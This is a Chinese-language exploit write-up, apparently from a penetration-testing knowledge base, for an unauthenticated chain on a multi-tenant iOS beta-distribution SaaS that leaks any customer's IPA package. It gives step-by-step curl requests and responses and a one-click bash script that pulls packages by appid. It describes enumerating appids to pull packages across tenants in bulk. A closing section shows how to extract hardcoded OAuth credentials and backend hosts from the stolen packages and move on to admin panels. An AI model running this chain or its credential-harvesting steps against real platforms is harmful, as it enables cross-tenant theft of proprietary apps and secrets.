# 非预期 downloadKey → inhouse → plist 链泄露任意 App 的 IPA 安装包（osskey）

## 原理

「App 内测分发」SaaS 的 iOS OTA 分发链四环均无会话校验：

1. GET /clientapi/app/getinfo?appid=<appid> —— 未登录即返回该应用 downloadKey；
2. GET /clientapi/app/inhouse?appid=<appid>&k=<downloadKey>&c=<任意UDID>&lang=zh_CN
   —— 服务端签发 itms-services manifest URL（内含 /mapi/plist?cmduuid=<32hex>）；
3. GET /mapi/plist?cmduuid=<32hex> —— 无任何 Cookie 返回完整 plist，software-package 的
   url 即 IPA 的 osskey 直链；
4. GET /clientapi/app/ipa?osskey=<32hex> —— 取包。两种实现变体：
   A) 301 跳对象存储签名 URL（.../private/ipa/signed/<md5>.ipa?wsSecret=...）；
   B) 直接 200 application/octet-stream 回吐整包。

整条链可完全脱离浏览器（curl 直连），凭 appid 批量取包。

## 影响

- 完整 IPA 泄露：可反编译/重签名分发；内测包常含硬编码 API 域名、AppSecret、OAuth Basic 凭据、私有 SDK 配置。
- 内测/灰度分发控制失效（appid 即唯一凭据）；平台是多租户的，同一原语可跨租户拖任意客户的包。
- appid 可枚举 + 链路可脚本化 => 全平台包体可批量拖走。
- 变体 A 下签名 URL 外泄：/clientapi/app/ipa 返回带 wsSecret 的存储签名地址，可绕过前端直取对象存储。

## 手工复现（无 Cookie / 无 Token，仅需一个存在 appid）

### 1) 非预期取得 downloadKey（每次请求轮换，现取现用）

```bash
curl -sk --noproxy '*' 'https://<host>/clientapi/app/getinfo?appid=<appid>&android=true&lang=en_US'
```

```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{"code":0,"message":"success","data":{"appid":"<appid>","name":"<AppName>","bid":"<bundle-id>",
 "version":"<ver>","downloadMode":"inhouse","downloadKey":"<epoch>_<32hex>",...}}
```

`downloadMode` 为 `inhouse` 才走本链（`ad`/`enterprise` 等模式路径不同）。

### 2) 无鉴权签发指向 /mapi/plist 的安装清单地址

```bash
curl -sk --noproxy '*' 'https://<host>/clientapi/app/inhouse?appid=<appid>&k=<downloadKey>&c=00008030-000000000000000E&lang=zh_CN'
```

```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 169

{"code":0,"message":"success","data":"itms-services://?action=download-manifest&url=https://<cdn>/mapi/plist%3Fcmduuid%3D<32hex>"}
```

`c`（UDID）可为任意值，实测 `abc` 亦可。

### 3) 无 Cookie 直接取 plist（拿 osskey）

```bash
curl -sk --noproxy '*' 'https://<cdn>/mapi/plist?cmduuid=<cmduuid>'
```

```http
HTTP/1.1 200 OK
Content-Type: application/xml; charset=utf-8
Content-Length: 1211

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist ...>
 <dict><key>items</key><array><dict><key>assets</key><array><dict>
   <key>kind</key><string>software-package</string>
   <key>url</key><string>https://<cdn>/clientapi/app/ipa?osskey=<32hex></string>
 ...
```

`cmduuid` 为一次性 32 位十六进制；随机值返回 200 空 body。
plist 里的主机可能与入口 host 不同（泛解析/多 CDN），以响应体为准。

### 4) 下载 IPA

```bash
curl -skL --noproxy '*' -D- -o app.ipa 'https://<cdn>/clientapi/app/ipa?osskey=<32hex>'
```

变体 A：`301` → `Location: https://<oss>.zstodz.com/private/ipa/signed/<md5>.ipa?wsSecret=...`，跟随即得完整包；
变体 B：直接 `200 application/octet-stream` + `Content-Length`，无需跟随跳转。
`ls -l app.ipa` / `file app.ipa` 复核。

## 一键脚本（bash）

```bash
#!/usr/bin/env bash
# usage: ./ipa_expose.sh <host> <appid> [out.ipa]
H="https://$1"; A="$2"; OUT="${3:-$2.ipa}"
UA='Mozilla/5.0'; CURL="curl -sk --noproxy * -A $UA"
J=$($CURL "$H/clientapi/app/getinfo?appid=$A&android=true&lang=en_US")
K=$(printf '%s' "$J" | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["downloadKey"])') || { echo "no downloadKey: $J"; exit 1; }
M=$($CURL "$H/clientapi/app/inhouse?appid=$A&k=$K&c=00008030-000000000000000E&lang=zh_CN")
U=$(printf '%s' "$M" | python3 -c 'import sys,json,urllib.parse as p;d=json.load(sys.stdin)["data"];print(p.unquote(d.split("url=",1)[1]))')
echo "[*] plist: $U"
P=$($CURL "$U")
O=$(echo "$P" | grep -o 'osskey=[0-9a-f]*' | head -1 | sed 's/osskey=//')
echo "[*] osskey: $O"
BASE=$(echo "$U" | sed 's#/mapi/plist.*#/clientapi/app/ipa#')
$CURL -L -o "$OUT" "$BASE?osskey=$O"
ls -l "$OUT"; file "$OUT"
```

## 判据 / 常见失败

- 成立：第 2 步拿到 itms-services manifest + 第 3 步 plist 有 osskey URL + 第 4 步落盘为 IPA/zip。
- 阴性对照（必做）：同前缀猜测叶名（download/plist/getplist/getipa/direct/package… 16 个）应全部 404 且响应体与随机叶名 md5 同构，才排除「泛化兜底处理器」造成的假阳性。
- downloadKey 每次请求轮换 —— 旧 key 会失败，必须现取现用。
- appid 不存在 → getinfo 返回 `{"code":501,"message":"应用【X】不存在"}`。
- cmduuid 一次性，重复用或填错 → 200 空 body。
- 泛解析 CDN：清单/osskey 里的主机名与入口可能不同，一律用响应体里返回的 host。
- 代理改写 Host 会打偏，加 `--noproxy '*'`。
- 平台机制与具体应用无关，换任意存在 appid 同样成立（跨租户）。

---

## 变体 B：IPA 由 /clientapi/app/ipa 直接 200 二进制（无 301）

task#37 / finding_id=814（2026-11-19）实测在另一套同源白标实例上观察到的差别，链路前三步一致：

```
H  = https://<dist-subdomain>            # CloudFront 前端
H2 = https://<plist-host>                # plist/ipa 所在域名，与 H 不同（由 inhouse 响应给出）

1) GET $H/clientapi/app/getinfo?appid=<appid>&android=true&lang=en_US
   -> 200, content-length 1019
      {"code":0,"data":{"appid":"<appid>","name":"<AppName>","bid":"<bundle-id>",
       "version":"<ver>","downloadMode":"inhouse","downloadKey":"<key>"}}
2) GET $H/clientapi/app/inhouse?appid=<appid>&k=<key>&c=00008030-000000000000000E&lang=zh_CN
   -> 200, 171B
      {"code":0,"data":"itms-services://?action=download-manifest&url=https://<plist-host>/mapi/plist%3Fcmduuid%3D<32hex>"}
3) GET $H2/mapi/plist?cmduuid=<cmduuid>
   -> 200 application/xml, 1223B
      <key>url</key><string>https://<plist-host>/clientapi/app/ipa?osskey=<32hex></string>
4) GET $H2/clientapi/app/ipa?osskey=<32hex>
   -> 200 application/octet-stream
      Content-Length: 26173352          # 整包直出，不是 301
      file => "iOS/iPadOS IPA file containing <App>.app"
      unzip -l => Payload/<App>.app/Info.plist, CFBundleIdentifier=<bundle-id>
```

判据补充：变体 B 下 curl 不加 -L 也是完整包；用 `curl -sI` 会得到 Content-Length 但 body 为空，别据此误判「不可下载」。

## 变体 A 第三实例（task#40 / finding_id=859，2026-11-19）

同一原语在第三套白标实例（CloudFront 入口 + 独立 plist 域名 + 第三方对象存储）上全环复现，三跳三域名，说明是平台机制而非单点：

```
H   = https://<dist-subdomain>.cloudfront.net    # 入口：SPA + /clientapi
H2  = https://<plist-host>                       # 由 inhouse 响应给出的 plist/ipa 主机
OSS = https://<bucket>.zstodz.com                # 301 后的私签直链落点
```

1) GET $H/clientapi/app/getinfo?appid=<appid>&android=true&lang=zh_CN
   -> 200 {"code":0,"data":{"name":"<AppName>","bid":"<bundle-id>","version":"<ver>",
      "downloadMode":"inhouse","downloadKey":"<epoch>_<32hex>"}}
2) GET $H/clientapi/app/inhouse?appid=<appid>&k=<downloadKey>&c=00008030-000000000000000E&lang=zh_CN
   -> 200 {"code":0,"data":"itms-services://?action=download-manifest&url=https://<H2>/mapi/plist%3Fcmduuid%3D<32hex>"}
3) GET $H2/mapi/plist?cmduuid=<32hex>
   -> 200 application/xml; charset=utf-8
      <key>url</key><string>https://<H2>/clientapi/app/ipa?osskey=<32hex></string>
4) GET $H2/clientapi/app/ipa?osskey=<32hex>
   -> 301 Location: $OSS/private/ipa/signed/<md5>.ipa?wsSecret=<...>&wsTime=<...>
   -> 跟随 200 application/octet-stream, Content-Length: 41599134
      file => "iOS/iPadOS IPA file"，Payload/Runner.app（Flutter）
```

要点：
- 入口、plist/ipa、对象存储是三个不同域名，必须逐跳跟随响应体给出的 host，不要自己拼 URL。
- 301 的 Location 带 wsSecret/wsTime 私签参数，该 URL 本身即可离线/绕过前端批量取包。
- 同实例 appid 枚举命中 6 个（1gnqq1 / 2llzqw / 3h9s5k / 4vv6ij / 5qxxlv / 1vl2ne），
  分属不同租户的支付/钱包类包与测试包 → 跨租户成立。
- 同实例 GET /publicres/res/jump.mobileprovision 匿名可读（12058B），strings 可见共享企业签名身份
  （TeamName / TeamIdentifier / ProvisionsAllDevices=true），见条目
  `app-dist-spa-jump-mobileprovision-anon-enterprise-signing-me`。
- 包体 40MB 级（含 Flutter 资源），下载耗时明显；批量前先落 osskey 清单再限速取。

证伪条件：inhouse 拒绝任意 UDID、plist 回空 body、或 ipa 需签名/鉴权 403 → 本链不成立。

## 拿到包之后的兑现路径（本链真正的价值）

1. `unzip -o app.ipa -d pkg/ && ls pkg/Payload/<App>.app/`
2. 找 JS bundle：`find pkg -name "*.jsbundle" -o -name "*.js" | head`，再
   `grep -aoE '[A-Za-z0-9+/]{20,}={0,2}' <bundle> | while read s; do echo "$s" | base64 -d 2>/dev/null | grep -q ':' && echo "$s => $(echo $s|base64 -d)"; done`
   —— 命中形如 `<user>:<pass>` 的硬编码 OAuth Basic（入库时一律脱敏为 <REDACTED>）。
3. `grep -aoE 'https?://[a-z0-9.-]+' <bundle> | sort -u` 得完整后端主机池，作为后台/服务器面横向资产；
   凭据 + 主机池组合常可直接推到管理员后台与业务 API。
4. Info.plist / *.plist 里的 URLScheme、AssociatedDomains、SDK key 同理可用于前端逆向与协议还原。

## 关联

- 元数据面（bid / downloadKey / webclip / appid 枚举判据）：条目
  `app-dist-spa-clientapi-getinfo-webclip-unauth-appid-enum`
- 共享企业描述文件匿名可读：条目 `app-dist-spa-jump-mobileprovision-anon-enterprise-signing-me`